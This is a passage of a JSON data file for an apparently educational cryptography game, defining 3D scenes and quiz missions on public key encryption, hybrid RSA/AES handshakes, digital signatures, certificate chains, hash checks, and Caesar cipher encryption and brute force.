      "ok": "✅ 5 → <b>10</b> keys, 100 → <b>4,950</b> keys: the <b>key distribution problem</b>. Public key cryptography helps share keys safely.",
      "fx": [
       {
        "o": "grp",
        "do": "screen",
        "v": [
         "#w 2 friends → 1",
         "#g 5 friends → 10",
         "#g 100 staff → 4,950"
        ]
       }
      ]
     }
    ]
   },
   "w17Mailbox": {
    "title": "Sara's Public Mailbox",
    "q": "How can Omar send Sara a secret without sharing a secret key first?",
    "guide": "cryptoW17",
    "icon": "📬",
    "tag": "PUBLIC KEY · MAILBOX & HANDSHAKE",
    "h3": "Sara's public key and the secure chat",
    "story": "**Sara** wants a secret file from **Omar**. They never met to share a key. Sara has a **key pair**: a **public key** for everyone and a **private key** only for her. Later a **browser** and a **server** set up a secure chat.",
    "env": {
     "floor": "#1c1917",
     "wall": "#3f3f46",
     "pat": "grid",
     "night": true,
     "accent": "#22c55e"
    },
    "props": [
     {
      "t": "sign",
      "id": "sg",
      "x": 0,
      "z": -6.45,
      "y0": 6.1,
      "w": 8,
      "h": 0.95,
      "txt0": "PUBLIC KEY CRYPTOGRAPHY",
      "nolabel": true
     },
     {
      "t": "person",
      "id": "sara",
      "x": -7.0,
      "z": -1.6,
      "c": "#0f766e",
      "style": "hijab",
      "hc": "#be185d",
      "label": "Sara",
      "r": 20
     },
     {
      "t": "cabinet",
      "id": "mbox",
      "x": -4.6,
      "z": -3.6,
      "c": "#1d4ed8",
      "label": "Sara's mailbox"
     },
     {
      "t": "card",
      "id": "pub",
      "x": -3.6,
      "z": 0.2,
      "c": "#22c55e",
      "label": "Sara's PUBLIC key",
      "s": 1.4
     },
     {
      "t": "card",
      "id": "prv",
      "x": -7.4,
      "z": 2.4,
      "c": "#ef4444",
      "label": "Sara's PRIVATE key",
      "s": 1.2
     },
     {
      "t": "person",
      "id": "hack",
      "x": -0.6,
      "z": 0.2,
      "c": "#111827",
      "style": "hood",
      "label": "Hacker",
      "r": 0
     },
     {
      "t": "person",
      "id": "omar",
      "x": 4.6,
      "z": -1.6,
      "c": "#92400e",
      "style": "ghutra",
      "label": "Omar",
      "r": -20
     },
     {
      "t": "laptop",
      "id": "olap",
      "x": 4.4,
      "z": 0.6,
      "label": "Omar's laptop",
      "txt": [
       "#w secret_file.pdf"
      ],
      "stitle": "SEND"
     },
     {
      "t": "laptop",
      "id": "brw",
      "x": -3.6,
      "z": 3.8,
      "label": "Browser",
      "txt": [
       "#w chat.example",
       "#m connecting…"
      ],
      "stitle": "BROWSER"
     },
     {
      "t": "server",
      "id": "srv",
      "x": 3.6,
      "z": 3.6,
      "label": "Web server",
      "s": 1.0
     },
     {
      "t": "board",
      "id": "cmp",
      "x": 7.4,
      "z": 1.6,
      "w": 2.6,
      "h": 1.6,
      "label": "Sym vs Asym",
      "txt": [
       "#b SYMMETRIC: 1 key",
       "#b ASYMMETRIC: pair",
       "#y HYBRID: both"
      ],
      "stitle": "COMPARE"
     }
    ],
    "links": [
     {
      "id": "l1",
      "a": "olap",
      "b": "mbox",
      "c": "#94a3b8",
      "arc": 1.8
     },
     {
      "id": "l2",
      "a": "olap",
      "b": "hack",
      "c": "#ef4444",
      "pc": "#fca5a5",
      "pk": 2
     },
     {
      "id": "l3",
      "a": "brw",
      "b": "srv",
      "c": "#94a3b8",
      "pk": 4
     }
    ],
    "missions": [
     {
      "k": "choose",
      "t": "Say who may have Sara's public key",
      "sec": "pub",
      "on": "pub",
      "say": "**Step 1.** Click **Sara's PUBLIC key**.",
      "q": "Who may have Sara's public key?",
      "opts": [
       "Only Sara",
       "Only Omar, if he promises to keep it secret",
       "Everyone — it can be shared",
       "Nobody"
      ],
      "ans": 2,
      "bad": {
       "0": "That is the private key.",
       "1": "The public key does not need to be secret."
      },
      "ok": "✅ The <b>public key</b> can be shared with <b>everyone</b>.",
      "fx": [
       {
        "o": "pub",
        "do": "badge",
        "v": "🌍 share it",
        "c": "#16a34a"
       }
      ]
     },
     {
      "k": "drag",
      "t": "Send Sara's public key to Omar",
      "sec": "pub",
      "from": "pub",
      "to": "omar",
      "say": "**Step 2.** Sara shares her public key. Drag **Sara's PUBLIC key** onto **Omar**.",
      "ok": "✅ Omar now has Sara's <b>public key</b>. No secret had to be shared.",
      "fx": [
       {
        "o": "omar",
        "do": "badge",
        "v": "🌍 Sara's public key",
        "c": "#16a34a"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Encrypt the file with the right key",
      "sec": "pub",
      "on": "olap",
      "say": "**Step 3.** Click **Omar's laptop**.",
      "q": "Which key does Omar use to encrypt the file for Sara?",
      "opts": [
       "Sara's public key",
       "Sara's private key",
       "His own private key",
       "No key"
      ],
      "ans": 0,
      "bad": {
       "1": "Omar does not have it — only Sara does.",
       "2": "Then only Omar's public key could open it, and everybody has that."
      },
      "ok": "✅ Omar encrypts with <b>Sara's public key</b>.",
      "fx": [
       {
        "o": "olap",
        "do": "screen",
        "v": [
         "#g 🔒 encrypted",
         "#y for Sara"
        ]
       },
       {
        "o": "l1",
        "do": "color",
        "v": "#22c55e"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Say what the hacker can do with the public key",
      "sec": "pub",
      "on": "hack",
      "say": "**Step 4.** The hacker intercepts the file and also knows Sara's public key. Click the **Hacker**.",
      "q": "Can the hacker decrypt the file?",
      "opts": [
       "Yes, with the public key",
       "No — only Sara's private key can decrypt it",
       "Yes, by asking Omar",
       "Yes, because the file is small"
      ],
      "ans": 1,
      "bad": {
       "0": "The public key encrypts; it cannot decrypt."
      },
      "ok": "✅ The hacker sees only <b>gibberish</b>. Only the <b>private key</b> decrypts.",
      "fx": [
       {
        "o": "hack",
        "do": "badge",
        "v": "🤷 gibberish",
        "c": "#d97706"
       }
      ]
     },
     {
      "k": "drag",
      "t": "Open the file with the private key",
      "sec": "pub",
      "from": "prv",
      "to": "mbox",
      "say": "**Step 5.** The file is in Sara's mailbox. Drag **Sara's PRIVATE key** onto **Sara's mailbox** to decrypt it.",
      "ok": "✅ Sara decrypts with her <b>private key</b>, which never left her hands.",
      "fx": [
       {
        "o": "mbox",
        "do": "badge",
        "v": "📄 file delivered",
        "c": "#16a34a"
       },
       {
        "o": "sara",
        "do": "badge",
        "v": "🔒 private key",
        "c": "#dc2626"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Explain the mailbox example",
      "sec": "pub",
      "on": "mbox",
      "say": "**Step 6.** Click **Sara's mailbox**.",
      "q": "How is public key cryptography like a mailbox?",
      "opts": [
       "Anyone can drop a letter in the slot, but only the owner with the key can open it",
       "Anyone can open it",
       "Only the postman can use it",
       "It has no lock"
      ],
      "ans": 0,
      "ok": "✅ <b>Public slot</b> = public key (anyone can lock). <b>Owner's key</b> = private key (only Sara unlocks)."
     },
     {
      "k": "order",
      "t": "Order the hybrid secure-chat handshake",
      "sec": "svsa",
      "say": "**Step 7.** The **Browser** and the **Web server** set up a secure chat. Put the steps in order.",
      "focus": "srv",
      "items": [
       "The browser connects to the server",
       "The server sends its RSA public key",
       "The browser encrypts a new AES session key with it",
       "The server decrypts the session key with its private key",
       "Both use fast AES for all chat data"
      ],
      "ok": "✅ <b>Hybrid encryption</b>: RSA shares the AES key safely, then fast AES protects the data.",
      "fx": [
       {
        "o": "brw",
        "do": "screen",
        "v": [
         "#g 🔒 chat.example",
         "#g AES session"
        ]
       },
       {
        "o": "l3",
        "do": "color",
        "v": "#22c55e"
       }
      ]
     },
     {
      "k": "sort",
      "t": "Sort symmetric vs asymmetric features",
      "sec": "svsa",
      "say": "**Step 8.** Look at the **Sym vs Asym** board and sort each feature.",
      "focus": "cmp",
      "buckets": [
       {
        "l": "Symmetric",
        "c": "#2563eb"
       },
       {
        "l": "Asymmetric",
        "c": "#16a34a"
       }
      ],
      "items": [
       {
        "txt": "One shared key",
        "b": 0,
        "why": "Symmetric = one key."
       },
       {
        "txt": "A public key and a private key",
        "b": 1,
        "why": "Asymmetric = key pair."
       },
       {
        "txt": "Fast — used for all the chat data",
        "b": 0,
        "why": "AES is fast."
       },
       {
        "txt": "Slower, but solves the key distribution problem",
        "b": 1,
        "why": "No secret has to be shared first."
       },
       {
        "txt": "AES",
        "b": 0,
        "why": "AES is symmetric."
       },
       {
        "txt": "RSA",
        "b": 1,
        "why": "RSA is asymmetric."
       }
      ],
      "ok": "✅ Real systems mix both: <b>hybrid encryption</b>.",
      "fx": [
       {
        "o": "cmp",
        "do": "pulse",
        "v": 1500
       }
      ]
     }
    ]
   },
   "w17Trust": {
    "title": "Signatures, Certificates & HTTPS",
    "q": "How do we know who sent data and that it was not changed?",
    "guide": "cryptoW17",
    "icon": "✍️",
    "tag": "TRUST CENTRE · SIGN · CERTIFY · HASH",
    "h3": "The trust centre",
    "story": "**Ali** signs an **invoice** for the **bank**. A shop proves its identity with a **certificate** from a **CA**. A company publishes a **SHA-256** hash for its installer. Then a **hospital** picks the right method for each job.",
    "env": {
     "floor": "#172554",
     "wall": "#1e3a8a",
     "pat": "grid",
     "night": true,
     "accent": "#60a5fa"
    },
    "props": [
     {
      "t": "sign",
      "id": "sg",
      "x": 0,
      "z": -6.45,
      "y0": 6.1,
      "w": 8,
      "h": 0.95,
      "txt0": "TRUST CENTRE · SIGN · CERTIFY · HASH",
      "nolabel": true
     },
     {
      "t": "person",
      "id": "ali",
      "x": -7.2,
      "z": -1.8,
      "c": "#92400e",
      "style": "ghutra",
      "label": "Ali",
      "r": 20
     },
     {
      "t": "doc",
      "id": "inv",
      "x": -5.4,
      "z": -0.6,
      "w": 1.2,
      "h": 1.6,
      "label": "Invoice",
      "txt": "INVOICE 1042\npay 500 SAR",
      "icon": "✍️"
     },
     {
      "t": "bank",
      "id": "bank",
      "x": -1.8,
      "z": -3.8,
      "label": "Bank"
     },
     {
      "t": "shield",
      "id": "root",
      "x": 2.0,
      "z": -3.6,
      "c": "#facc15",
      "label": "Root CA",
      "s": 1.0
     },
     {
      "t": "shield",
      "id": "mid",
      "x": 4.2,
      "z": -3.6,
      "c": "#a78bfa",
      "label": "Intermediate CA",
      "s": 0.9
     },
     {
      "t": "monitor",
      "id": "site",
      "x": 6.6,
      "z": -3.4,
      "w": 2.0,
      "label": "Shop certificate",
      "txt": [
       "#b shop.example",
       "#w X.509 · RSA key"
      ],
      "stitle": "CERTIFICATE"
     },
     {
      "t": "cyl",
      "id": "c1",
      "x": 0.4,
      "z": 0.0,
      "h": 0.7,
      "r0": 0.55,
      "c": "#16a34a",
      "label": "CA signature"
     },
     {
      "t": "cyl",
      "id": "c2",
      "x": 3.2,
      "z": 0.0,
      "h": 0.7,
      "r0": 0.55,
      "c": "#16a34a",
      "label": "Domain name"
     },
     {
      "t": "cyl",
      "id": "c3",
      "x": 6.0,
      "z": 0.0,
      "h": 0.7,
      "r0": 0.55,
      "c": "#16a34a",
      "label": "Expiry date"
     },
     {
      "t": "cyl",
      "id": "c4",
      "x": 1.8,
      "z": 1.7,
      "h": 0.7,
      "r0": 0.55,
      "c": "#64748b",
      "label": "Website colour"
     },
     {
      "t": "cyl",
      "id": "c5",
      "x": 4.6,
      "z": 1.7,
      "h": 0.7,
      "r0": 0.55,
      "c": "#64748b",
      "label": "Server speed"
     },
     {
      "t": "server",
      "id": "dl",
      "x": -5.8,
      "z": 3.2,
      "label": "Download server",
      "s": 1.0
     },
     {
      "t": "laptop",
      "id": "user",
      "x": -3.0,
      "z": 3.6,
      "label": "User's laptop",
      "txt": [
       "#w installer.exe",
       "#y hash: ?"
      ],
      "stitle": "DOWNLOAD"
     },
     {
      "t": "building",
      "id": "hosp",
      "x": 1.2,
      "z": 4.2,
      "w": 2.4,
      "h": 2.4,
      "c": "#e0f2fe",
      "label": "Hospital"
     },
     {
      "t": "building",
      "id": "clin",
      "x": 6.0,
      "z": 4.2,
      "w": 2.0,
      "h": 2.0,
      "c": "#dcfce7",
      "label": "Clinic"
     }
    ],
    "links": [
     {
      "id": "l1",
      "a": "inv",
      "b": "bank",
      "c": "#94a3b8",
      "arc": 1.2
     },
     {
      "id": "l2",
      "a": "dl",
      "b": "user",
      "c": "#94a3b8"
     },
     {
      "id": "l3",
      "a": "hosp",
      "b": "clin",
      "c": "#94a3b8",
      "pk": 3
     }
    ],
    "missions": [
     {
      "k": "choose",
      "t": "Choose the key Ali signs with",
      "sec": "sig",
      "on": "inv",
      "say": "**Step 1.** Ali signs the invoice. Click the **Invoice**.",
      "q": "A digital signature is made by signing the **hash** of the invoice with…",
      "opts": [
       "the bank's public key",
       "Ali's private key",
       "Ali's public key",
       "a password"
      ],
      "ans": 1,
      "bad": {
       "2": "Everyone has Ali's public key — anyone could fake the signature."
      },
      "ok": "✅ Ali signs the hash with his <b>private key</b>.",
      "fx": [
       {
        "o": "inv",
        "do": "badge",
        "v": "✍️ signed",
        "c": "#16a34a"
       },
       {
        "o": "l1",
        "do": "color",
        "v": "#22c55e"
       }
      ]
     },
     {
      "k": "order",
      "t": "Order the signature check at the bank",
      "sec": "sig",
      "say": "**Step 2.** Put the signature steps in order, from Ali to the bank.",
      "focus": "bank",
      "items": [
       "Ali writes the invoice",
       "Ali hashes the invoice",
       "Ali signs the hash with his private key and sends it",
       "The bank hashes the invoice it received",
       "The bank opens the signature with Ali's public key",
       "Both hashes match → the invoice is genuine"
      ],
      "ok": "✅ Matching hashes prove <b>who sent it</b> and that it was <b>not changed</b>.",
      "fx": [
       {
        "o": "bank",
        "do": "badge",
        "v": "✔ VALID",
        "c": "#16a34a"
       }
      ]
     },
     {
      "k": "form",
      "t": "Name what a valid signature proves",
      "sec": "sig",
      "say": "**Step 3.** Complete what the valid signature proves.",
      "focus": "bank",
      "fields": [
       {
        "id": "a",
        "l": "It came from Ali",
        "opts": [
         "confidentiality",
         "authentication",
         "speed"
        ],
        "ans": 1
       },
       {
        "id": "b",
        "l": "Nothing was changed",
        "opts": [
         "integrity",
         "availability",
         "compression"
        ],
        "ans": 0
       },
       {
        "id": "c",
        "l": "Key used to check it",
        "opts": [
         "Ali's private key",
         "Ali's public key",
         "the bank's private key"
        ],
        "ans": 1
       }
      ],
      "ok": "✅ A digital signature proves <b>authentication</b> and <b>integrity</b>, checked with the sender's <b>public key</b>."
     },
     {
      "k": "seq",
      "t": "Follow the chain of trust",
      "sec": "cert",
      "say": "**Step 4.** The shop's certificate is trusted through a **chain**. Click from the top of the chain down to the website.",
      "on": [
       "root",
       "mid",
       "site"
      ],
      "steps": [
       "Intermediate CA",
       "Shop certificate"
      ],
      "ok": "✅ <b>Root CA</b> → <b>Intermediate CA</b> → <b>website certificate</b>.",
      "fx": [
       {
        "o": "site",
        "do": "screen",
        "v": [
         "#g 🔒 shop.example",
         "#g trusted chain"
        ]
       }
      ]
     },
     {
      "k": "choose",
      "t": "Say what a certificate links",
      "sec": "cert",
      "on": "site",
      "say": "**Step 5.** Click the **Shop certificate**.",
      "q": "A passport links a photo to a name. What does a digital certificate link?",
      "opts": [
       "A website's public key to its identity",
       "A password to a username",
       "A file to its size",
       "Two private keys"
      ],
      "ans": 0,
      "ok": "✅ A certificate (X.509, signed by a <b>CA</b>) links a <b>public key</b> to an <b>identity</b>."
     },
     {
      "k": "pick",
      "t": "Find the three checks of the browser",
      "sec": "cert",
      "say": "**Step 6.** Before showing the padlock the browser runs **three checks**. Click all three.",
      "on": [
       "c1",
       "c2",
       "c3"
      ],
      "need": 3,
      "no": {
       "c4": "The colour of a site proves nothing.",
       "c5": "Speed is not part of trust."
      },
      "ok": "✅ <b>CA signature</b>, <b>domain name</b> and <b>expiry date</b>.",
      "fx": [
       {
        "o": "site",
        "do": "badge",
        "v": "🔒 padlock",
        "c": "#16a34a"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Check the downloaded installer",
      "sec": "hash",
      "on": "user",
      "say": "**Step 7.** The company published the installer's **SHA-256** hash. Click the **User's laptop**.",
      "q": "The hash the user calculates is different from the published one. What does that mean?",
      "opts": [
       "The file is genuine",
       "The file was changed — do not install it",
       "The internet is slow",
       "SHA-256 is broken"
      ],
      "ans": 1,
      "bad": {
       "0": "A genuine file gives exactly the same hash."
      },
      "ok": "✅ A <b>mismatch</b> means the file was changed. A match means it is genuine.",
      "fx": [
       {
        "o": "user",
        "do": "screen",
        "v": [
         "#w installer.exe",
         "#r hash ✖ MISMATCH"
        ]
       },
       {
        "o": "dl",
        "do": "shake",
        "v": 600
       }
      ]
     },
     {
      "k": "sort",
      "t": "Choose the right method for the hospital",
      "sec": "choose",
      "say": "**Step 8.** The **Hospital** sends patient records to the **Clinic**. Match each job to its method.",
      "focus": "hosp",
      "buckets": [
       {
        "l": "AES",
        "c": "#2563eb"
       },
       {
        "l": "RSA",
        "c": "#16a34a"
       },
       {
        "l": "Digital signature",
        "c": "#7c3aed"
       },
       {
        "l": "SHA-256",
        "c": "#d97706"
       }
      ],
      "items": [
       {
        "txt": "Encrypt the large patient records quickly",
        "b": 0,
        "why": "Symmetric AES is fast."
       },
       {
        "txt": "Protect the AES key on its way to the clinic",
        "b": 1,
        "why": "Asymmetric RSA shares keys safely."
       },
       {
        "txt": "Prove the hospital sent the records",
        "b": 2,
        "why": "Signatures prove the sender."
       },
       {
        "txt": "Detect any change to the records",
        "b": 3,
        "why": "Hashing checks integrity."
       }
      ],
      "ok": "✅ AES encrypts · RSA protects the key · signature proves the sender · SHA-256 detects change.",
      "fx": [
       {
        "o": "clin",
        "do": "badge",
        "v": "✔ safe delivery",
        "c": "#16a34a"
       },
       {
        "o": "l3",
        "do": "color",
        "v": "#22c55e"
       }
      ]
     }
    ]
   },
   "w15Wheel": {
    "kind": "crypto",
    "title": "Cipher Wheel Workshop",
    "q": "How does the key change every letter?",
    "guide": "cryptoW15",
    "icon": "🎡",
    "tag": "CRYPTO WORKBENCH · CAESAR WHEEL",
    "h3": "Crypto Workbench — the Caesar Wheel",
    "story": "Use the **Caesar Wheel** to encrypt and decrypt messages yourself. Follow the steps, watch the rings turn, then answer.",
    "tools": [
     "caesar"
    ],
    "missions": [
     {
      "t": "Encrypt HELLO with key 3",
      "sec": "caesar",
      "tool": "caesar",
      "say": "**Mission 1.** Encrypt the word from your guide's example.",
      "need": [
       [
        "caesar.mode",
        "enc",
        "Click **🔒 ENCRYPT** under MODE."
       ],
       [
        "caesar.key",
        3,
        "Press **+** until the KEY shows **3**."
       ],
       [
        "caesar.input",
        "HELLO",
        "Type **HELLO** in the input box."
       ]
      ],
      "ask": [
       {
        "l": "Ciphertext",
        "accept": [
         "KHOOR"
        ]
       }
      ],
      "hint": "Read the CIPHERTEXT (OUTPUT) box.",
      "ok": "✅ HELLO → <b>KHOOR</b> with key 3. Every letter moved 3 places."
     },
     {
      "t": "Find the key where outer A meets inner D",
      "sec": "wheel",
      "tool": "caesar",
      "say": "**Mission 2.** Turn the inner ring until **outer A meets inner D** (look at the arrow at the top and the LETTER MAP).",
      "need": [
       [
        "caesar.key",
        3,
        "Turn the ring until **A → D** shows in LETTER MAP."
       ]
      ],
      "ask": [
       {
        "l": "Key",
        "accept": [
         "3"
        ]
       },
       {
        "l": "Outer C gives inner",
        "accept": [
         "F"
        ]
       }
      ],
      "hint": "Find C in the top row of LETTER MAP and read the letter below it.",
      "ok": "✅ Key <b>3</b>: A→D and C→<b>F</b>."
     },
     {
      "t": "Encrypt CAT for Leo",
      "sec": "wheel",
      "tool": "caesar",
      "say": "**Mission 3.** Mia encrypts **CAT** for Leo with their shared key **3**.",
      "need": [
       [
        "caesar.mode",
        "enc",
        "Mode **ENCRYPT**."
       ],
       [
        "caesar.key",
        3,
        "Key **3**."
       ],
       [
        "caesar.input",
        "CAT",
        "Type **CAT**."
       ]
      ],
      "ask": [
       {
        "l": "Ciphertext Mia sends",
        "accept": [
         "FDW"
        ]
       }
      ],
      "ok": "✅ CAT → <b>FDW</b>."
     },
     {
      "t": "Decrypt FDW back to plaintext",
      "sec": "wheel",
      "tool": "caesar",
      "say": "**Mission 4.** Leo uses the wheel **in reverse**.",
      "need": [
       [
        "caesar.mode",
        "dec",
        "Click **🔓 DECRYPT**."
       ],
       [
        "caesar.key",
        3,
        "Key **3**."
       ],
       [
        "caesar.input",
        "FDW",
        "Type the received note **FDW**."
       ]
      ],
      "ask": [
       {
        "l": "Plaintext",
        "accept": [
         "CAT"
        ]
       }
      ],
      "ok": "✅ FDW → <b>CAT</b>: decrypting shifts every letter back."
     },
     {
      "t": "Encrypt SECRET with key 5",
      "sec": "caesar",
      "tool": "caesar",
      "say": "**Mission 5.** New friends use the key **5**. Encrypt **SECRET**.",
      "need": [
       [
        "caesar.mode",
        "enc",
        "Mode **ENCRYPT**."
       ],
       [
        "caesar.key",
        5,
        "Set the key to **5**."
       ],
       [
        "caesar.input",
        "SECRET",
        "Type **SECRET**."
       ]
      ],
      "ask": [
       {
        "l": "Ciphertext",
        "accept": [
         "XJHWJY"
        ]
       }
      ],
      "ok": "✅ SECRET → <b>XJHWJY</b> with key 5."
     },
     {
      "t": "Decrypt a note from Leo",
      "sec": "caesar",
      "tool": "caesar",
      "say": "**Mission 6.** Leo sends **FDHVDU** with key 3. What does it say?",
      "need": [
       [
        "caesar.mode",
        "dec",
        "Mode **DECRYPT**."
       ],
       [
        "caesar.key",
        3,
        "Key **3**."
       ],
       [
        "caesar.input",
        "FDHVDU",
        "Type the note **FDHVDU**."
       ]
      ],
      "ask": [
       {
        "l": "Plaintext",
        "accept": [
         "CAESAR"
        ]
       }
      ],
      "ok": "✅ FDHVDU → <b>CAESAR</b>."
     },
     {
      "t": "Think: what does key 0 do?",
      "sec": "caesar",
      "tool": "caesar",
      "say": "**Mission 7.** Experiment! Set the key to **0** and type any word.",
      "need": [
       [
        "caesar.key",
        0,
        "Turn the key to **0**."
       ],
       [
        "caesar.input",
        {
         "ne": ""
        },
        "Type **any word** in the input box."
       ]
      ],
      "q": "What happens with key 0 — and is it a good key?",
      "opts": [
       "Every letter moves 26 places — very strong",
       "The text does not change — useless as a key",
       "All letters become A",
       "The text is deleted"
      ],
      "ans": 1,
      "bad": {
       "0": "Look at the output: is it different from the input?"
      },
      "ok": "✅ Key 0 changes nothing. That is why the Caesar cipher really has only <b>25</b> useful keys."
     },
     {
      "t": "Decrypt using ENCRYPT mode only",
      "sec": "wheel",
      "tool": "caesar",
      "set": {
       "caesar.input": "KHOOR"
      },
      "say": "**Mission 8. Think!** Mia's wheel is stuck in **ENCRYPT** mode. She must turn **KHOOR** back into **HELLO** anyway. Find the key that does it.",
      "need": [
       [
        "caesar.mode",
        "enc",
        "Keep the mode on **ENCRYPT**."
       ],
       [
        "caesar.input",
        "KHOOR",
        "The input is **KHOOR**."
       ],
       [
        "caesar.output",
        "HELLO",
        "Turn the key until the output is **HELLO**."
       ]
      ],
      "ask": [
       {
        "l": "Key that works",
        "accept": [
         "23"
        ]
       }
      ],
      "ok": "✅ Key <b>23</b>: moving forward 23 = moving back 3 (3 + 23 = 26, a full turn)."
     }
    ]
   },
   "w15Break": {
    "kind": "crypto",
    "title": "Break It & Measure It",
    "q": "How fast can a key be broken?",
    "guide": "cryptoW15",
    "icon": "🔓",
    "tag": "CRYPTO WORKBENCH · ATTACK & DEFEND",
    "h3": "Crypto Workbench — attack and defend",
    "story": "Play **Eve**: break Caesar notes with **brute force**. Then measure keys with the **Key Strength** calculator and protect backups with a **symmetric** key.",
    "tools": [
     "brute",
     "caesar",
     "keyspace",
     "sym"
    ],
    "missions": [
     {
      "t": "Brute-force the note KHOOR",
      "sec": "brute",
      "tool": "brute",
      "say": "**Mission 1.** Eve intercepted **KHOOR**. Try every key.",
      "need": [
       [
        "brute.input",
        "KHOOR",
        "Type **KHOOR** in INTERCEPTED CIPHERTEXT."
       ],
       [
        "brute.text",
        "HELLO",
        "Click the row that is a **real word**."
       ]
      ],
      "ask": [
       {
        "l": "Key",
        "accept": [
         "3"
        ]
       }
      ],
      "ok": "✅ At key <b>3</b> the text is HELLO — a real word."
     },
     {
      "t": "Break an unknown note",
      "sec": "brute",
      "tool": "brute",
      "say": "**Mission 2.** A new note is intercepted: **TLLA HA UVVU**. Nobody tells you the key!",
      "need": [
       [
        "brute.input",
        "TLLA HA UVVU",
        "Type **TLLA HA UVVU**."
       ],
       [
        "brute.text",
        "MEET AT NOON",
        "Find and click the row that makes **sense**."
       ]
      ],
      "ask": [
       {
        "l": "Key",
        "accept": [
         "7"
        ]
       },
       {
        "l": "Secret message",
        "accept": [
         "MEET AT NOON"
        ]
       }
      ],
      "ok": "✅ Key <b>7</b>: MEET AT NOON. Brute force found it in seconds."
     },
     {
      "t": "Prove the key on the Caesar wheel",
      "sec": "caesar",
      "tool": "caesar",
      "say": "**Mission 3.** Prove your answer: decrypt the same note on the **Caesar Wheel**.",
      "need": [
       [
        "caesar.mode",
        "dec",
        "Mode **DECRYPT**."
       ],
       [
        "caesar.key",
        7,
        "Set the key you found (**7**)."
       ],
       [
        "caesar.input",
        "TLLA HA UVVU",
        "Type **TLLA HA UVVU**."
       ],
       [
        "caesar.output",
        "MEET AT NOON",
        "Check that the output says **MEET AT NOON**."
       ]
      ],
      "ok": "✅ The wheel confirms it: with the right key, decryption restores the plaintext."
     },
     {
      "t": "Measure the Caesar key space",
      "sec": "brute",
      "tool": "keyspace",
      "say": "**Mission 4.** Why was Eve so fast? Measure the Caesar cipher.",
      "need": [
       [
        "keyspace.kind",
        "bits",
        "Click **🧮 CIPHER KEY**."
       ],
       [
        "keyspace.algo",
        "caesar",
        "Choose **Caesar**."
       ]
      ],
      "ask": [
       {
        "l": "Possible keys",
        "accept": [
         "25"
        ]
       }
      ],
      "ok": "✅ Only <b>25</b> keys — a tiny key space."
     },
     {
      "t": "Count 4-digit PIN combinations",
      "sec": "keylen",
      "tool": "keyspace",
      "say": "**Mission 5.** Measure a **4-digit PIN**.",
      "need": [
       [
        "keyspace.kind",
        "pin",
        "Click **🔢 PIN**."
       ],
       [
        "keyspace.len",
        4,
        "Set the LENGTH to **4**."
       ]
      ],
      "ask": [
       {
        "l": "Combinations",
        "accept": [
         "10000",
         "10,000"
        ]
       }
      ],
      "ok": "✅ 10 × 10 × 10 × 10 = <b>10,000</b>."
     },
     {
      "t": "Count 8-digit PIN combinations",
      "sec": "keylen",
      "tool": "keyspace",
      "say": "**Mission 6.** Now make the PIN **twice as long**: 8 digits.",
      "need": [
       [
        "keyspace.kind",
        "pin",
        "Keep **🔢 PIN**."
       ],
       [
        "keyspace.len",
        8,
        "Set the LENGTH to **8**."
       ]
      ],
      "ask": [
       {
        "l": "Combinations",
        "accept": [
         "100000000",
         "100,000,000"
        ]
       }
      ],
      "q": "Twice the length gives how many combinations?",
      "ok": "✅ <b>100,000,000</b> — 10,000 times more, not just twice!"
     },
     {
      "t": "Compare DES with AES-256",
      "sec": "keylen",
      "tool": "keyspace",
      "say": "**Mission 7.** The audit compares the old **DES** key with **AES-256** at **1 billion guesses per second**.",
      "need": [
       [
        "keyspace.kind",
        "bits",
        "Click **🧮 CIPHER KEY**."
       ],
       [
        "keyspace.speed",
        1000000000,
        "ATTACKER SPEED: **1 billion guesses / second**."
       ],
       [
        "keyspace.algo",
        "aes256",
        "Look at **DES** first, then choose **AES-256**."
       ]
      ],
      "q": "DES needs about 2.3 years at this speed. What about AES-256?",
      "opts": [
       "About 5 years",
       "About the same",
       "So long it is impractical (far longer than the age of the universe)",
       "Less than DES"
      ],
      "ans": 2,
      "bad": {
       "1": "Look at TIME TO TRY THEM ALL — compare the numbers.",
       "3": "A longer key always means MORE possible keys."
      },
      "ok": "✅ A longer key → far more keys → brute force becomes <b>impractical</b>. That is why AES-256 replaces DES."
     },
     {
      "t": "Send a backup with a shared AES key",
      "sec": "sym",
      "tool": "sym",
      "say": "**Mission 8.** Office A sends the nightly backup to Office B. Both offices share the key **BACKUP-KEY-77**.",
      "need": [
       [
        "sym.key",
        "BACKUP-KEY-77",
        "SENDER key: **BACKUP-KEY-77**."
       ],
       [
        "sym.msg",
        {
         "has": "backup"
        },
        "Type a message with the word **backup**."
       ],
       [
        "sym.sent",
        true,
        "Click **🔒 ENCRYPT & SEND**."
       ],
       [
        "sym.ok",
        true,
        "RECEIVER: type the **same** key and click **🔓 DECRYPT**."
       ]
      ],
      "q": "One key locked AND unlocked the backup. What is this called?",
      "opts": [
       "Symmetric encryption",
       "Hashing",
       "Brute force",
       "A Caesar wheel"
      ],
      "ans": 0,
      "ok": "✅ <b>Symmetric encryption</b>: the same secret key encrypts and decrypts."
     }
    ]
   },
   "w16Lock": {
    "kind": "crypto",
    "title": "Symmetric Lock Lab",
    "q": "What happens with the right key, a wrong key, blocks and streams?",
    "guide": "cryptoW16",
    "icon": "🔐",
    "tag": "CRYPTO WORKBENCH · SYMMETRIC LOCK",
    "h3": "Crypto Workbench — the Symmetric Lock",
    "story": "Be **Ravi** and **Mona**. Encrypt with a shared key, try a wrong key, and see how **block** and **stream** ciphers cut the data.",
    "tools": [
     "sym"
    ],
    "missions": [
     {
      "t": "Encrypt Ravi's message",
      "sec": "symk",
      "tool": "sym",
      "say": "**Mission 1.** Ravi and Mona agreed on the key **RM-2026**. Ravi sends: **Meet at the library at 4**.",
      "need": [
       [
        "sym.key",
        "RM-2026",
        "SENDER key: **RM-2026**."
       ],
       [
        "sym.msg",
        "Meet at the library at 4",
        "Message: **Meet at the library at 4**."
       ],
       [
        "sym.sent",
        true,
        "Click **🔒 ENCRYPT & SEND**."
       ]
      ],
      "q": "Look at NETWORK · HACKER SEES. What is it?",
      "opts": [
       "The readable message",
       "Ciphertext (hex numbers)",
       "The key RM-2026",
       "Nothing at all"
      ],
      "ans": 1,
      "ok": "✅ The hacker sees only <b>ciphertext</b>."
     },
     {
      "t": "Decrypt with the same key",
      "sec": "symk",
      "tool": "sym",
      "say": "**Mission 2.** Mona decrypts.",
      "need": [
       [
        "sym.rkey",
        "RM-2026",
